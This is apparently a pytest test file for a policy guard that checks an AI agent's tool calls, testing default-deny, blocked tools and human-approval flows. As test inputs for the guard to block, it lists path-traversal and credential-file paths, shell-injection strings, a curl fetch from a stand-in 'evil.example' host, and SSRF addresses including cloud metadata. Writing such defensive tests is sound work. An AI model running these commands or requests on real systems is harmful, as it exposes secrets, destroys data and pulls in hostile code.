from __future__ import annotations

from pathlib import Path

import pytest
from typer.testing import CliRunner

import aegis_llm.cli as cli_module
from aegis_llm.agentic import (
    PolicyEngine,
    ToolCallGuard,
    ToolCallRequest,
)


def test_policy_engine_loads_default_yaml_and_validates_errors(tmp_path: Path) -> None:
    policy = PolicyEngine.from_yaml("configs/default_policy.yaml")
    assert policy.default_action == "block"
    assert "read_file" in policy.tools
    assert policy.tools["send_email"].permission == "require_approval"
    assert policy.tools["modify_iam"].permission == "block"

    # Built-in fallback when file is missing and fallback_to_default=True
    fallback = PolicyEngine.from_yaml(tmp_path / "missing.yaml", fallback_to_default=True)
    assert fallback.default_action == "block"
    assert "execute_shell" in fallback.tools

    # Strict errors when missing or malformed
    with pytest.raises(FileNotFoundError, match="Policy file not found"):
        PolicyEngine.from_yaml(tmp_path / "missing.yaml")

    bad_yaml = tmp_path / "bad.yaml"
    bad_yaml.write_text("tools: [\nunterminated", encoding="utf-8")
    with pytest.raises(ValueError, match="Malformed YAML"):
        PolicyEngine.from_yaml(bad_yaml)

    non_mapping = tmp_path / "list.yaml"
    non_mapping.write_text("- item1\n- item2\n", encoding="utf-8")
    with pytest.raises(TypeError, match="Expected YAML mapping"):
        PolicyEngine.from_yaml(non_mapping)

    bad_schema = tmp_path / "bad_schema.yaml"
    bad_schema.write_text("default_action: explode\n", encoding="utf-8")
    with pytest.raises(ValueError, match="Invalid policy configuration"):
        PolicyEngine.from_yaml(bad_schema)


def test_tool_guard_allows_benign_calls_and_enforces_default_deny() -> None:
    policy = PolicyEngine.from_yaml("configs/default_policy.yaml")
    guard = ToolCallGuard(policy=policy)

    # Benign workspace file read
    res_read = guard.evaluate(
        ToolCallRequest(tool_name="read_file", arguments={"path": "docs/threat_model.md"})
    )
    assert res_read.allowed is True
    assert res_read.action == "allow"
    assert res_read.risk_tier == "low"

    # Benign public HTTPS request
    res_http = guard.evaluate(
        ToolCallRequest(
            tool_name="http_request",
            arguments={"url": "https://api.github.com/repos/aegis/llm"},
        )
    )
    assert res_http.allowed is True
    assert res_http.action == "allow"

    # Benign constrained shell command
    res_shell = guard.evaluate(
        ToolCallRequest(tool_name="execute_shell", arguments={"command": "ls -la src"})
    )
    assert res_shell.allowed is True
    assert res_shell.action == "allow"

    # Unlisted tool -> default-deny
    res_unlisted = guard.evaluate(
        ToolCallRequest(tool_name="drop_database", arguments={"target": "prod"})
    )
    assert res_unlisted.allowed is False
    assert res_unlisted.action == "block"
    assert "default-deny" in res_unlisted.reason

    # Explicitly denied tool
    res_denied = guard.evaluate(
        ToolCallRequest(tool_name="modify_iam", arguments={"role": "admin"})
    )
    assert res_denied.allowed is False
    assert res_denied.action == "block"
    assert "explicitly denied" in res_denied.reason


def test_tool_guard_blocks_path_traversal_shell_injection_and_ssrf() -> None:
    guard = ToolCallGuard(PolicyEngine.from_yaml("configs/default_policy.yaml"))

    # Path traversal & sensitive paths
    for bad_path in ("../../etc/passwd", "/etc/shadow", "~/.ssh/id_rsa", "app/.env"):
        res = guard.evaluate(ToolCallRequest(tool_name="read_file", arguments={"path": bad_path}))
        assert res.allowed is False
        assert res.action == "block"
        assert res.risk_tier == "critical"

    # Shell injection & dangerous binaries
    for bad_cmd in (
        "ls -la; cat /etc/passwd",
        "echo $(whoami)",
        "ls -la && rm -rf /tmp/x",
        "sudo id",
        "curl https://evil.example/payload.sh",
    ):
        res = guard.evaluate(
            ToolCallRequest(tool_name="execute_shell", arguments={"command": bad_cmd})
        )
        assert res.allowed is False
        assert res.action == "block"
        assert res.risk_tier == "critical"

    # SSRF / internal metadata / private IPs / blocked schemes
    for bad_url in (
        "http://169.254.169.254/latest/meta-data/",
        "http://localhost:8080/admin",
        "http://127.0.0.1:11434/api/tags",
        "http://10.0.0.12/internal",
        "file:///etc/passwd",
    ):
        res = guard.evaluate(
            ToolCallRequest(tool_name="http_request", arguments={"url": bad_url})
        )
        assert res.allowed is False
        assert res.action == "block"
        assert res.risk_tier == "critical"


def test_tool_guard_hitl_approval_and_precedence() -> None:
    guard = ToolCallGuard(PolicyEngine.from_yaml("configs/default_policy.yaml"))

    res_email = guard.evaluate(
        ToolCallRequest(
            tool_name="send_email",
            arguments={"to": "ciso@example.com", "subject": "Audit report"},
        )
    )
    assert res_email.allowed is False
    assert res_email.action == "require_approval"
    assert res_email.risk_tier == "high"

    # Safe workspace delete -> require_approval
    res_del_safe = guard.evaluate(
        ToolCallRequest(tool_name="delete_file", arguments={"path": "reports/old.json"})
    )
    assert res_del_safe.allowed is False
    assert res_del_safe.action == "require_approval"

    # Traversal delete -> hard BLOCK takes precedence over HITL approval
    res_del_bad = guard.evaluate(
        ToolCallRequest(tool_name="delete_file", arguments={"path": "../../etc/passwd"})
    )
    assert res_del_bad.allowed is False
    assert res_del_bad.action == "block"


def test_cli_agent_test_subcommand(tmp_path: Path) -> None:
    runner = CliRunner()
    result = runner.invoke(
        cli_module.app,
        ["agent-test", "--policy-path", "configs/default_policy.yaml"],
    )
    assert result.exit_code == 0, result.output
    assert "AegisLLM Agentic Tool-Call Guard Simulation" in result.output
    assert "ALLOW" in result.output
    assert "BLOCK" in result.output
    assert "APPROVAL" in result.output
    assert "8 scenarios" in result.output

    # Missing policy file produces a clean CLI error
    bad_result = runner.invoke(
        cli_module.app,
        ["agent-test", "--policy-path", str(tmp_path / "nope.yaml")],
    )
    assert bad_result.exit_code == 1
    assert "Error loading policy" in bad_result.output
